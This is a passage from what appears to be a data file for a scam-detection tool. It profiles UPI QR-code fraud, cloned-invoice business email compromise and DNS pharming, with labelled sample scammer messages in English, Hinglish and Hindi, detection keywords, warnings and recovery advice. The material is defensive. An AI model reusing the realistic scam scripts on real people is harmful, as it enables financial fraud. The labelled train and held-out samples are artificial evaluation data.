      { stage_no: 0, lang: 'hi', channel: 'fake_website', source_type: 'user_report', split: 'train', text: 'एक साइट ने कैप्चा जांच के नाम पर Win+R और Ctrl+V दबाने को कहा। पावरशेल विंडो खुलकर बंद हुई और बाद में मेरे ब्राउज़र के सारे सेव पासवर्ड व क्रिप्टो वॉलेट खाली हो गए।', signals: ['malware_delivery', 'credential_harvest', 'session_hijack'], next: 'अन्य ऑनलाइन खातों पर भी कब्जा हो सकता है।', interv: 'कंप्यूटर का इंटरनेट बंद कर एंटीवायरस स्कैन करें और दूसरे सुरक्षित डिवाइस से सभी पासवर्ड बदलें।' },
      { stage_no: 3, lang: 'en', channel: 'browser_popup', source_type: 'scammer_message', split: 'train', text: 'Verification Step 2/2: PowerShell security check running—wait 15 seconds while the verification certificate installs and your browser restarts.', signals: ['malware_delivery', 'urgency'], next: 'Stealer payload drops persistence tasks and loads a malicious browser extension.', interv: 'Disconnect network immediately and run a full offline malware scan.' },
      { stage_no: 4, lang: 'en', channel: 'browser_popup', source_type: 'scammer_message', split: 'train', text: 'Browser Extension "Cloudflare Verify Helper v1.2" installed. Do not disable or remove this extension or site verification will reset.', signals: ['malware_delivery', 'escalation_chain'], next: 'Extension persists across reboots to harvest cookies, tokens, and wallet phrases.', interv: 'Remove unknown browser extensions, delete scheduled tasks, and rotate passwords from a clean device.' },
      { stage_no: 5, lang: 'en', channel: 'fake_website', source_type: 'scammer_message', split: 'train', text: 'Session Sync Warning: Your browser tokens were exported to hxxps://session-vault-sync[.]example/unlock—re-enter your wallet recovery phrase to restore access.', signals: ['credential_harvest', 'session_hijack', 'link_click'], next: 'Exfiltrated passwords and crypto seeds are drained immediately.', interv: 'Never enter a wallet seed online; move assets to a clean hardware wallet and reset all passwords.' }
    ],
    warning: {
      en: 'This closely matches a Fake CAPTCHA / ClickFix Malware pattern. Snoopy highlights pattern risk rather than certainty, but real CAPTCHAs never instruct you to press Win+R, open PowerShell/Terminal, or paste commands. Close the page immediately without running anything.',
      hinglish: 'Yeh message ya popup Fake CAPTCHA / ClickFix Malware pattern se milta-julta lag raha hai. Koi bhi asli CAPTCHA aapko Win+R dabane ya PowerShell/Terminal mein command paste karne ko nahi kehta. Turant page band kar dein.',
      hi: 'यह संदेश या पॉपअप नकली कैप्चा (ClickFix) मैलवेयर के पैटर्न जैसा है। कोई भी असली कैप्चा आपको Win+R दबाने या पावरशेल/टर्मिनल में कमांड पेस्ट करने के लिए नहीं कहता। कृपया तुरंत पेज बंद कर दें।'
    },
    preventive_actions: [
      'Never press Win+R, open Terminal, or paste clipboard commands instructed by a webpage.',
      'Only update browsers via official built-in update menus.',
      'Keep hardware/OS security enabled and avoid storing unencrypted wallet seeds in browsers.'
    ],
    recovery: [
      'If a command was executed, disconnect Wi-Fi/Ethernet immediately, scan or cleanly reinstall the OS, and remove unknown browser extensions.',
      'From a separate clean device, change all saved passwords, revoke active sessions, and transfer any remaining crypto.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 (if financial theft occurred) and file at cybercrime.gov.in.',
      'Report compromised domains to CERT-In and Google Safe Browsing.'
    ],
    extra_cross_refs: [
      { scam_id: 44, relation: 'shared_channel_mechanism' },
      { scam_id: 62, relation: 'shared_pretext' },
      { scam_id: 66, relation: 'shared_channel_mechanism' },
      { scam_id: 68, relation: 'escalation_neighbor' },
      { scam_id: 69, relation: 'escalation_neighbor' }
    ],
    likely_next: [43, 68, 69],
    extra_sources: []
  },

  34: {
    aliases: ['UPI QR Receive Money Scam', 'OLX Buyer QR Scam', 'Tampered Shop Sticker QR Scam', 'क्यूआर कोड / QRishing भुगतान घोटाला'],
    category: 'financial_qr_upi',
    taxonomy: { domain: 'financial', vector: 'qr_upi', fraud_type: 'malicious_qr_payment_inversion_and_sticker_swap', impersonated_entity_type: 'utility' },
    risk_level: 'critical',
    severity: { financial_impact: 'critical', identity_risk: 'low', urgency_pressure: 'high', target_vulnerability: ['olx_sellers', 'merchants', 'restaurant_and_parking_users'] },
    profile: {
      what_it_is: 'Fraudsters send QR codes on OLX/WhatsApp claiming the seller must scan and enter a UPI PIN to receive payment—often looping repeated scans after claiming failures—or paste tampered QR stickers over restaurant menus, parking meters, and fake utility bills so victims authorize instant outgoing debits.',
      summary: 'Sellers and consumers are tricked into scanning malicious or tampered QR codes and entering UPI PINs under the false claim of receiving money or paying bills.',
      boundaries: {
        includes: ['OLX/marketplace buyers sending QR codes to "receive" payment', 'Physically pasted-over merchant/parking/restaurant QR stickers', 'Fake electricity-bill or wedding-invite QR links opening pre-filled UPI debits'],
        excludes: ['Fake airline/hotel customer-care SEO helplines (#20)', 'Concert/match ticket advance-fee resale (#21)'],
        closest_confusable_scam_ids: [20, 21, 51, 73]
      },
      how_it_unfolds: 'In marketplace scams, a fake buyer agrees without bargaining and sends a QR code asking the seller to enter their UPI PIN to accept the money, claiming "failed transaction" to trigger multiple debits. In offline/bill variants, tampered stickers or urgent bill notices route payments directly to fraudster accounts.',
      updated_variants: ['Tampered shopkeeper merchant QR stickers diverting daily store receipts', 'QR codes inside fake wedding-card APKs or electricity disconnection notices', 'Repeated "transaction failed, scan again" multi-debit loops'],
      how_it_was_exposed: 'Reported in Times of India (Pune ₹3.97 lakh OLX mattress QR scam; Pune ₹40,000 laptop QR scam; Delhi ₹1.40 lakh tampered merchant QR arrest) and India Today QR safety guides.',
      actor_profile: 'Marketplace UPI fraudsters and physical QR-sticker tamperers.',
      typical_targets: ['secondhand_sellers', 'shop_owners', 'bill_payers', 'diners'],
      typical_channels: ['whatsapp', 'qr_code_offline', 'sms', 'upi_app_collect'],
      scammer_goal: 'Unauthorized outgoing UPI payment authorization via PIN entry',
      what_they_steal: ['upi_account_balances'],
      artifacts_requested: ['qr_scan_and_upi_pin', 'repeat_qr_scan']
    },
    tactic_tags: ['qr_or_collect_request', 'payment_request', 'urgency', 'escalation_chain', 'brand_impersonation', 'off_platform_move', 'link_click'],
    psychological_triggers: ['payment_inversion_confusion', 'urgency', 'sunk_cost', 'routine_scan_habit'],
    keywords_hinglish: ['qr scan karke pin daalo paise aayenge', 'olx buyer ne qr bheja', 'transaction fail hua dobara scan karo', 'dukaan ka qr sticker badla', 'electricity bill qr scan'],
    keywords_hi: ['पैसे पाने के लिए क्यूआर स्कैन', 'यूपीआई पिन डालते ही पैसे कटे', 'ओएलएक्स खरीदार क्यूआर स्कैम', 'दुकान के क्यूआर स्टिकर में छेड़छाड़', 'पेमेंट फेल बताकर बार-बार स्कैन कराना'],
    weighted_keywords: [
      { term: 'enter your upi pin to receive', lang: 'en', weight: 0.96 },
      { term: 'scan this qr', lang: 'en', weight: 0.86 },
      { term: 'qr scan karke pin daalo paise aayenge', lang: 'hinglish', weight: 0.96 },
      { term: 'transaction fail hua dobara scan karo', lang: 'hinglish', weight: 0.92 },
      { term: 'पैसे पाने के लिए यूपीआई पिन डालें', lang: 'hi', weight: 0.96 },
      { term: 'क्यूआर स्कैन करते ही खाते से पैसे कटे', lang: 'hi', weight: 0.94 }
    ],
    benign_lookalikes: [
      'Receiving money into your UPI account automatically without scanning any QR code or entering your UPI PIN, or paying a merchant whose verified payee name matches the printed shop/bill name.'
    ],
    hi_user_reports: [
      'मैं ऑनलाइन गद्दा बेच रहा था और खरीदार ने पेमेंट भेजने के नाम पर क्यूआर कोड भेजा। पिन डालते ही पैसे आने के बजाय मेरे खाते से Rs. 3,97,000 कट गए।',
      'उन्होंने ट्रांजेक्शन फेल होने का बहाना बनाकर मुझसे कई बार क्यूआर स्कैन करवाया; बाद में पता चला कि पिन सिर्फ पैसे भेजने के लिए होता है।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: 'I want to buy your mattress/laptop right now at full price—sending QR to transfer advance!', cues: ['off_platform_move', 'too_good_to_true'], intervention: 'Never scan a buyer’s QR code when you are the one supposed to receive money.', risk: 'medium' },
      { phase: 'pretext_setup', phrase: 'This is a merchant collect QR / restaurant menu QR—scanning and entering PIN only verifies receipt.', cues: ['qr_or_collect_request'], intervention: 'In UPI, scanning a QR and entering your PIN ALWAYS sends money out, never receives.', risk: 'critical' },
      { phase: 'extraction', phrase: 'Amount Rs. 15,000 is pre-filled—enter your UPI PIN quickly before the request times out.', cues: ['payment_request', 'urgency'], intervention: 'Always read the payee name and whether it says "Pay" before entering any UPI PIN.', risk: 'critical' },
      { phase: 'escalation', phrase: 'Oh, it showed failed on my side! Scan this new QR for Rs. 30,000 and both amounts will return together.', cues: ['escalation_chain', 'qr_or_collect_request'], intervention: 'Stop scanning immediately; check your own bank SMS and passbook.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Multiple debits authorized; buyer blocks number or tampered sticker peeled off.', cues: ['escalation_chain'], intervention: 'Report the beneficiary UPI ID and UTRs immediately to your bank and 1930.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 2, source_type: 'scammer_message', text: 'I am sending a QR code to pay for your listing. Scan it and enter your UPI PIN to receive Rs. 15,000. It is a merchant receive request, not a debit. I will send the screenshot right after.', signals: ['qr_or_collect_request', 'payment_request'], next: 'Entering the UPI PIN debits Rs. 15,000, after which buyer claims it failed and sends another QR.', interv: 'Do not scan any QR or enter your UPI PIN to receive money—receiving never requires a PIN.' },
      { stage_no: 3, source_type: 'scammer_message', text: 'Order Table 04: Scan this table QR to view the menu and confirm your Rs. 1,450 order. When your UPI app prompts for your UPI PIN, enter it to lock your reservation—the charge adjusts automatically at checkout.', signals: ['qr_or_collect_request', 'payment_request'], next: 'Tampered sticker routes payment to a fraudster’s personal UPI handle.', interv: 'Check for pasted-over stickers and verify the payee name with the waiter before paying.' },
      { stage_no: 1, source_type: 'scammer_message', text: 'Your electricity bill of Rs. 6,420 is pending. Scan this QR at hxxps://ebill-qr-pay[.]example/quick or pay immediately today or your power connection will be cut tonight.', signals: ['brand_impersonation', 'qr_or_collect_request', 'deadline', 'link_click'], next: 'QR opens a pre-filled personal UPI debit or malicious payment page.', interv: 'Pay electricity bills strictly inside your official power board app or verified BBPS app.' }
    ],
    extra_samples: [
      { stage_no: 4, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Sir, the Rs. 40,000 payment failed from our army canteen account due to limit. Scan this fresh Rs. 80,000 QR and enter your PIN once—both your item price and refund will credit together in 1 minute.', signals: ['escalation_chain', 'qr_or_collect_request', 'urgency'], next: 'Victim loses escalating multiples across consecutive scans.', interv: 'Never scan a repeat QR after a claimed failure; check your actual bank balance first.' },
      { stage_no: 0, lang: 'en', channel: 'whatsapp', source_type: 'user_report', split: 'dev', text: 'I was selling my used mattress online for Rs. 15,000, scanned the buyer’s QR code thinking I would receive payment, and after repeated scans lost Rs. 3,97,000.', signals: ['qr_or_collect_request', 'escalation_chain', 'payment_request'], next: 'Funds move rapidly through linked mule accounts.', interv: 'Call 1930 immediately and log a UPI dispute in your bank app with all UTR numbers.' },
      { stage_no: 2, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Bhaiya aapka samaan pasand aaya, main Rs. 15,000 bhej raha hoon. Yeh QR code scan karke apna UPI PIN daal do toh paise aapke account mein credit ho jayenge.', signals: ['qr_or_collect_request', 'payment_request'], next: 'PIN daalte hi paise aane ki jagah account se kat jayenge.', interv: 'Paise lene ke liye kabhi QR scan nahi karte aur kabhi UPI PIN nahi daalte!' },
      { stage_no: 4, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'Sir pehla transaction fail dikha raha hai, aap naya QR scan karke dobara PIN daal dijiye, double refund aur item ka paisa ek saath aa jayega.', signals: ['escalation_chain', 'qr_or_collect_request', 'urgency'], next: 'Baar-baar scan karne se poora bank balance khaali ho jayega.', interv: 'Ek baar bhi paisa kate toh turant ruk jaayein aur apna bank SMS check karein.' },
      { stage_no: 2, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'मैं आपका सामान खरीदने के लिए Rs. 15,000 भेज रहा हूं। पैसे प्राप्त करने के लिए यह क्यूआर कोड स्कैन करें और अपना यूपीआई पिन डालें, राशि तुरंत खाते में आ जाएगी।', signals: ['qr_or_collect_request', 'payment_request'], next: 'पिन डालते ही पैसे आने के बजाय आपके खाते से कट जाएंगे।', interv: 'पैसे पाने के लिए कभी क्यूआर स्कैन न करें और न ही यूपीआई पिन डालें।' },
      { stage_no: 4, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'सर पिछला पेमेंट सर्वर के कारण अटक गया है। कृपया यह नया क्यूआर कोड फिर से स्कैन कर पिन डालें, दोनों रकम एक साथ वापस आ जाएंगी।', signals: ['escalation_chain', 'qr_or_collect_request', 'urgency'], next: 'हर स्कैन पर खाते से और बड़ी रकम डेबिट होती जाएगी।', interv: 'दोबारा स्कैन बिल्कुल न करें; तुरंत अपना बैंक बैलेंस जांचें और कॉल काट दें।' },
      { stage_no: 0, lang: 'hi', channel: 'whatsapp', source_type: 'user_report', split: 'train', text: 'ऑनलाइन पुराना सामान बेचते समय खरीदार ने पेमेंट देने के नाम पर क्यूआर कोड भेजा। पिन डालते ही मेरे खाते से Rs. 3,97,000 कट गए।', signals: ['qr_or_collect_request', 'escalation_chain', 'payment_request'], next: 'म्यूल खातों से पैसा आगे बढ़ने से पहले तुरंत रिपोर्ट जरूरी है।', interv: 'तुरंत 1930 पर कॉल करें और बैंक ऐप में यूपीआई ट्रांजेक्शन विवाद दर्ज करें।' },
      { stage_no: 5, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Server maintenance closed today’s marketplace payout. Your refund ticket QR9920 is queued for 7 working days—do not call or message this number.', signals: ['escalation_chain', 'fake_receipt'], next: 'Buyer blocks victim while stolen UPI funds move through mule accounts.', interv: 'Raise an immediate UPI fraud dispute with your bank and report all UTRs to 1930.' }
    ],
    warning: {
      en: 'This closely matches a QRishing / Malicious QR Payment Scam pattern. Snoopy highlights pattern risk rather than certainty, but in UPI you NEVER scan a QR code or enter your UPI PIN to receive money—doing so always authorizes an outgoing payment.',
      hinglish: 'Yeh message QRishing / Fake QR Payment Scam pattern se milta-julta lag raha hai. Yaad rakhein: UPI mein paise PAANE ke liye kabhi QR scan nahi karte aur kabhi UPI PIN nahi daalte. PIN daalne se hamesha paise kat-te hain.',
      hi: 'यह संदेश क्यूआर कोड (QRishing) भुगतान घोटाले के पैटर्न जैसा है। ध्यान रखें कि यूपीआई में पैसे प्राप्त करने के लिए कभी भी क्यूआर कोड स्कैन नहीं किया जाता और न ही यूपीआई पिन डाला जाता है।'
    },
    preventive_actions: [
      'Never scan a QR code or enter your UPI PIN to receive money or a refund.',
      'Check shop/restaurant QR stickers for pasted-over tampering and verify the displayed payee name.',
      'Pay electricity/utility bills only through official utility apps, never via random QR images.'
    ],
    recovery: [
      'Do not perform any repeat "recovery" scans; check your bank passbook immediately.',
      'Raise an instant UPI fraud dispute with your bank and save the QR image and UTRs.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 immediately.',
      'Report at cybercrime.gov.in and on the marketplace platform (OLX/Facebook).'
    ],
    extra_cross_refs: [
      { scam_id: 51, relation: 'shared_pretext' },
      { scam_id: 73, relation: 'shared_pretext' }
    ],
    likely_next: [20, 31],
    extra_sources: []
  },

  35: {
    aliases: ['Vendor Invoice Bank-Change BEC', 'Cloned Supplier Email Thread Fraud', 'CEO/Accounts Wire Redirection', 'क्लोन फिशिंग / बिजनेस ईमेल कॉम्प्रोमाइज'],
    category: 'financial_bec_clone_phishing',
    taxonomy: { domain: 'financial', vector: 'web_phishing', fraud_type: 'clone_phishing_invoice_account_swap', impersonated_entity_type: 'employer' },
    risk_level: 'critical',
    severity: { financial_impact: 'critical', identity_risk: 'high', urgency_pressure: 'high', target_vulnerability: ['finance_teams', 'msme_owners', 'procurement_managers'] },
    profile: {
      what_it_is: 'Attackers intercept or clone an ongoing vendor/client email thread—copying the exact signature, logo, and quoted history—and send a lookalike reply attaching a revised PDF invoice with a different bank account number. Urgent audit excuses discourage phone verification, diverting lakhs or crores via NEFT/RTGS.',
      summary: 'Cloned vendor email threads attach altered PDF invoices with new bank details and audit excuses, diverting large B2B NEFT/RTGS payments.',
      boundaries: {
        includes: ['Cloned supplier/client email threads swapping bank account numbers in PDF invoices', 'Lookalike vendor domains or spoofed reply-to headers in ongoing B2B threads', 'WhatsApp follow-ups claiming director approval to bypass callbacks'],
        excludes: ['Generic fake BitB Google/Microsoft SSO popups (#32)', 'AI-cloned boss voice calls (#14)'],
        closest_confusable_scam_ids: [12, 14, 32, 47, 48]
      },
      how_it_unfolds: 'After compromising a mailbox or registering a one-letter-off vendor domain, attackers monitor real billing cycles. Right before settlement, they reply in-thread attaching a revised invoice claiming an audit requires using an alternate bank account, instructing accounts staff not to call, and layering the RTGS/NEFT transfer out immediately.',
      updated_variants: ['One-character lookalike corporate vendor domains', 'In-thread invoice PDF tampering paired with WhatsApp "director approved" urgency', 'Compromised vendor mailbox creating silent forwarding rules'],
      how_it_was_exposed: 'Reported in Times of India (Pune ₹43 lakh cloned email; Pune pharma ₹1.9 crore; Mumbai publishing ₹1.7 crore) and The Indian Express (ONGC ₹197 crore duplicated email fraud).',
      actor_profile: 'Business Email Compromise (BEC) syndicates targeting corporate finance and procurement workflows.',
      typical_targets: ['corporate_accounts_payable', 'exporters_importers', 'sme_business_owners'],
      typical_channels: ['email', 'whatsapp'],
      scammer_goal: 'Diversion of high-value B2B invoice settlements into mule corporate accounts',
      what_they_steal: ['corporate_rtgs_neft_transfers', 'vendor_invoice_credentials'],
      artifacts_requested: ['bank_account_change_transfer', 'utr_confirmation']
    },
    tactic_tags: ['cloned_thread', 'sender_spoofing', 'lookalike_domain', 'fake_document', 'authority_impersonation', 'urgency', 'deadline', 'payment_request'],
    psychological_triggers: ['thread_familiarity', 'authority_pressure', 'deadline_rush', 'verification_skip'],
    keywords_hinglish: ['updated bank details invoice', 'same email thread bank badla', 'neft rtgs new account', 'audit ke baad account change', 'director approved no call'],
    keywords_hi: ['क्लोन ईमेल इनवॉइस फ्रॉड', 'पुराने ईमेल थ्रेड में बैंक खाता बदलना', 'ऑडिट के बहाने नया बैंक खाता', 'फर्जी संशोधित इनवॉइस पीडीएफ', 'आरटीजीएस या एनईएफटी डायवर्जन'],
    weighted_keywords: [
      { term: 'updated bank details', lang: 'en', weight: 0.94 },
      { term: 'ignore the previous account', lang: 'en', weight: 0.94 },
      { term: 'revised invoice', lang: 'en', weight: 0.88 },
      { term: 'bank details badal gaye hain new account', lang: 'hinglish', weight: 0.94 },
      { term: 'director ne approve kiya call mat karo', lang: 'hinglish', weight: 0.92 },
      { term: 'संशोधित इनवॉइस में नया बैंक खाता', lang: 'hi', weight: 0.94 },
      { term: 'पिछले बैंक खाते को अनदेखा करें', lang: 'hi', weight: 0.94 }
    ],
    benign_lookalikes: [
      'A genuine vendor bank-account update verified out-of-band by calling the vendor’s previously known landline/finance head and matching formal GST/cancelled-cheque documentation.'
    ],
    hi_user_reports: [
      'मुझे मेरे सप्लायर के पुराने ईमेल थ्रेड जैसा ही ईमेल मिला जिसमें वही सिग्नेचर और लोगो था, बस संलग्न पीडीएफ इनवॉइस में बैंक खाता नंबर बदला हुआ था।',
      'हमारी अकाउंट्स टीम ने नए खाते में Rs. 43,00,000 ट्रांसफर कर दिए और बाद में सप्लायर ने बताया कि उन्होंने ऐसा कोई ईमेल नहीं भेजा था।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: '[Attacker studies compromised mailbox or registers lookalike domain agro-supply[.]example]', cues: ['cloned_thread', 'lookalike_domain'], intervention: 'Enable DMARC/SPF/DKIM alerts and external-sender banners on corporate mail.', risk: 'low' },
      { phase: 'pretext_setup', phrase: 'Re: Invoice #INV-2026-884 — Please find attached revised invoice; our primary bank is under audit.', cues: ['cloned_thread', 'sender_spoofing', 'fake_document'], intervention: 'Inspect the actual email address and Reply-To header character by character.', risk: 'high' },
      { phase: 'extraction', phrase: 'Kindly ignore the previous account number and remit Rs. 43,00,000 today to A/c 5010XXXX8821.', cues: ['payment_request', 'deadline'], intervention: 'Treat any mid-thread bank account change as high risk until verified by voice callback.', risk: 'critical' },
      { phase: 'escalation', phrase: 'Director has already approved this alternate account—no need to call the office, share UTR fast.', cues: ['authority_impersonation', 'urgency'], intervention: 'Never skip out-of-band callback verification using a previously saved phone number.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Funds layered across mule accounts before vendor discovers the unpaid legitimate invoice.', cues: ['escalation_chain'], intervention: 'Trigger an immediate bank SWIFT/RTGS recall and file a cybercrime/bank fraud alert.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 2, source_type: 'scammer_message', text: 'From: accounts@agro-suppliers[.]example | Dear Sir, please find attached our revised invoice with updated bank details. Kindly ignore the previous account number. Payment of Rs. 43,00,000 is due today. Regards, Accounts Team, Apex Agro Supplies.', signals: ['cloned_thread', 'lookalike_domain', 'fake_document', 'deadline'], next: 'Finance team wires funds to a mule account unless they call the vendor’s known phone.', interv: 'Verify any bank-account change by calling the vendor on an independently saved number.' },
      { stage_no: 3, source_type: 'scammer_message', text: 'This is a follow-up to our earlier mail thread. Our corporate bank has changed after the statutory audit; remit Rs. 19,50,000 to A/c 5020XXXX9912, IFSC HDFC000XXXX. Please confirm once done and share the UTR.', signals: ['cloned_thread', 'payment_request', 'sender_spoofing'], next: 'Attacker withdraws funds immediately upon receiving the UTR confirmation.', interv: 'Require two-person approval and phone-call confirmation before editing vendor bank masters.' },
      { stage_no: 4, source_type: 'scammer_message', text: 'Sir, our company account is under RBI audit today. Please transfer the Rs. 12,00,000 invoice balance to this alternate account via 98xxxxxx12 and share screenshot. Director has already approved it, no need to call the office.', signals: ['authority_impersonation', 'urgency', 'payment_request'], next: 'Pressure to bypass verification leads to irreversible RTGS/NEFT loss.', interv: 'Always verify director/vendor approvals via direct callback—never skip checks because a message says not to call.' }
    ],
    extra_samples: [
      { stage_no: 1, lang: 'en', channel: 'email', source_type: 'scammer_message', split: 'train', text: 'Re: Purchase Order PO-99412 — Hi Team, we are upgrading our ERP billing portal. Please hold yesterday’s payment and wait 30 minutes for our updated NEFT beneficiary PDF from finance@vendor-billing[.]example.', signals: ['cloned_thread', 'lookalike_domain'], next: 'Cloned reply arrives shortly with the attacker’s bank account details.', interv: 'Compare the exact domain spelling against past invoices in your ERP.' },
      { stage_no: 0, lang: 'en', channel: 'email', source_type: 'user_report', split: 'held_out_synthetic', text: 'We received an email replying inside an active supplier invoice thread with the exact same logo and signature, only the bank account in the attached PDF was changed, costing us Rs. 43,00,000.', signals: ['cloned_thread', 'fake_document', 'sender_spoofing'], next: 'Mailbox compromise or domain spoofing may still be active.', interv: 'Request an immediate RTGS recall from your bank, audit email forwarding rules, and call 1930.' },
      { stage_no: 3, lang: 'hinglish', channel: 'email', source_type: 'scammer_message', split: 'train', text: 'Dear Sir, purani mail ke continuation mein revised invoice bhej rahe hain. Audit ki wajah se hamara bank badal gaya hai—aaj Rs. 18,50,000 naye account 9010XXXX4412 mein NEFT karein aur UTR share karein.', signals: ['cloned_thread', 'payment_request', 'urgency'], next: 'Bina call verify kiye transfer karne par paisa mule account mein chala jayega.', interv: 'Purane mail thread mein bhi bank details change ho toh vendor ko purane number pe call karke confirm karein.' },
      { stage_no: 4, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'dev', text: 'Sir director meeting mein hain aur unhone is alternate account ko approve kar diya hai. Aaj closing hai isliye office call karne ki zaroorat nahi, turant Rs. 9,50,000 transfer karke screenshot bhejein.', signals: ['authority_impersonation', 'urgency', 'deadline'], next: 'Verification bypass karwa kar turant RTGS/UPI nikalwaya jayega.', interv: 'Director ya vendor ke saved number par call kiye bina kabhi alternate account mein paisa mat bhejein.' },
      { stage_no: 2, lang: 'hi', channel: 'email', source_type: 'scammer_message', split: 'train', text: 'महोदय, कृपया संलग्न संशोधित इनवॉइस देखें। ऑडिट के कारण हमारा बैंक खाता बदल गया है; कृपया पिछले खाते को छोड़कर आज Rs. 25,00,000 नए खाते में एनईएफटी करें और यूटीआर साझा करें।', signals: ['cloned_thread', 'fake_document', 'payment_request'], next: 'बिना जांच भुगतान करने पर पूरी राशि ठगों के म्यूल खाते में चली जाएगी।', interv: 'इनवॉइस में बैंक खाता बदलने पर हमेशा सप्लायर के पुराने सत्यापित फोन नंबर पर बात कर पुष्टि करें।' },
      { stage_no: 4, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'सर, निदेशक महोदय ने इस वैकल्पिक खाते को मंजूरी दे दी है। कार्यालय में कॉल करने की आवश्यकता नहीं है, भुगतान की अंतिम तिथि आज है इसलिए तुरंत Rs. 15,00,000 भेजकर रसीद साझा करें।', signals: ['authority_impersonation', 'urgency', 'deadline'], next: 'कॉल करने से रोककर अकाउंट्स टीम से गलत खाते में भुगतान कराया जाएगा।', interv: 'जब कोई संदेश फोन पर पुष्टि करने से रोके, तो उसे बड़ा खतरा मानें और सीधे कॉल करके जांचें।' },
      { stage_no: 0, lang: 'hi', channel: 'email', source_type: 'user_report', split: 'train', text: 'सप्लायर के पुराने ईमेल थ्रेड जैसा ही मेल आया जिसमें केवल पीडीएफ इनवॉइस का बैंक खाता नंबर बदला था। हमारी टीम ने Rs. 43,00,000 भेज दिए और बाद में धोखाधड़ी का पता चला।', signals: ['cloned_thread', 'fake_document', 'sender_spoofing'], next: 'ईमेल हैक या स्पूफिंग की जांच और बैंक रिकॉल आवश्यक है।', interv: 'तुरंत बैंक से फंड रिकॉल अनुरोध करें, ईमेल पासवर्ड बदलें और 1930 व cybercrime.gov.in पर रिपोर्ट करें।' },
      { stage_no: 5, lang: 'en', channel: 'email', source_type: 'scammer_message', split: 'train', text: 'From: accounts@agro-suppliers[.]example | Thank you for sharing the UTR. Our treasury desk has booked receipt; kindly hold all phone queries until Monday after audit sign-off.', signals: ['cloned_thread', 'escalation_chain'], next: 'Delaying tactic buys time to layer RTGS funds across mule accounts.', interv: 'Call the real vendor immediately and trigger an urgent bank RTGS recall.' }
    ],
    warning: {
      en: 'This closely matches a Clone Phishing / Business Email Compromise (BEC) pattern. Snoopy highlights pattern risk rather than certainty, but mid-thread vendor bank-account changes—especially paired with urgency or "do not call" instructions—require mandatory voice verification on a previously known number.',
      hinglish: 'Yeh message Clone Phishing / Business Email Compromise pattern se milta-julta lag raha hai. Kisi purane email thread mein achanak vendor ka bank account badalna aur call karne se mana karna bada risk signal hai. Purane saved number par call karke confirm karein.',
      hi: 'यह संदेश क्लोन फिशिंग / बिजनेस ईमेल कॉम्प्रोमाइज (BEC) पैटर्न जैसा प्रतीत होता है। चल रहे ईमेल थ्रेड में अचानक बैंक खाता बदलना और फोन पर पुष्टि न करने को कहना बड़ा जोखिम संकेत है। भुगतान से पहले सप्लायर के पुराने सत्यापित नंबर पर कॉल जरूर करें।'
    },
    preventive_actions: [
      'Enforce mandatory out-of-band voice verification to a previously saved number for every vendor bank-account change.',
      'Check exact sender and Reply-To domains; enable external-email warning banners.',
      'Configure SPF, DKIM, and DMARC and enable MFA on all corporate mailboxes.'
    ],
    recovery: [
      'Contact your bank’s corporate fraud desk immediately for an emergency RTGS/NEFT recall and beneficiary freeze.',
      'Audit mailbox forwarding/filter rules and reset credentials for both sender and recipient teams.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 and file at cybercrime.gov.in.',
      'Report the fraud to CERT-In and local economic offences / cyber police.'
    ],
    extra_cross_refs: [
      { scam_id: 12, relation: 'impersonation_sibling' },
      { scam_id: 14, relation: 'impersonation_sibling' },
      { scam_id: 47, relation: 'shared_pretext' },
      { scam_id: 48, relation: 'shared_pretext' }
    ],
    likely_next: [12, 48],
    extra_sources: []
  },

  36: {
    aliases: ['DNS Cache Poisoning Bank Scam', 'Router DNS Hijack Phishing', 'Fake NetBanking Maintenance Redirect', 'फार्मिंग / डीएनएस हाइजैकिंग स्कैम'],
    category: 'malware_dns_pharming',
    taxonomy: { domain: 'malware_remote', vector: 'web_phishing', fraud_type: 'dns_hijacking_and_router_pharming', impersonated_entity_type: 'bank' },
    risk_level: 'critical',
    severity: { financial_impact: 'critical', identity_risk: 'critical', urgency_pressure: 'medium', target_vulnerability: ['home_wifi_users', 'netbanking_customers', 'small_offices'] },
    profile: {
      what_it_is: 'Attackers alter home Wi-Fi router DNS settings (often exploiting default admin passwords), poison DNS caches, or edit hosts files so even when a user types their real bank URL correctly, traffic silently resolves to an attacker-controlled lookalike login page that captures user IDs, passwords, and real-time OTPs.',
      summary: 'Router DNS hijacking and cache poisoning silently redirect correctly typed banking URLs to cloned login pages that harvest passwords and OTPs.',
      boundaries: {
        includes: ['Home/office router DNS hijacking or hosts-file tampering redirecting bank domains', 'Cloned netbanking pages asking for unusual full card/PIN/OTP under maintenance pretexts'],
        excludes: ['Public airport/cafe fake Wi-Fi hotspots (#37)', 'Fake HTML login popups drawn inside phishing pages (#32)'],
        closest_confusable_scam_ids: [32, 37, 44, 64]
      },
      how_it_unfolds: 'Using default router credentials or server compromise, attackers point DNS lookups for major banks to a rogue server. When the victim opens netbanking, the cloned site shows a maintenance or KYC alert, collects password + card PIN + OTP, relays them to the real bank, drains funds, and later restores clean DNS.',
      updated_variants: ['Home broadband router DNS hijacking via default admin panels', 'Browser extension / hosts-file pharming paired with infostealers', 'HTTPS-enabled cloned netbanking pages with valid Let’s Encrypt certificates'],
      how_it_was_exposed: 'Documented by Axis Bank fraud-awareness advisories, Times of India pharming explainers, Razorpay technical guides, and The Hacker News router DNS hijacking reports.',
      actor_profile: 'Infrastructure-level credential harvesters targeting unpatched routers and registrar/DNS weaknesses.',
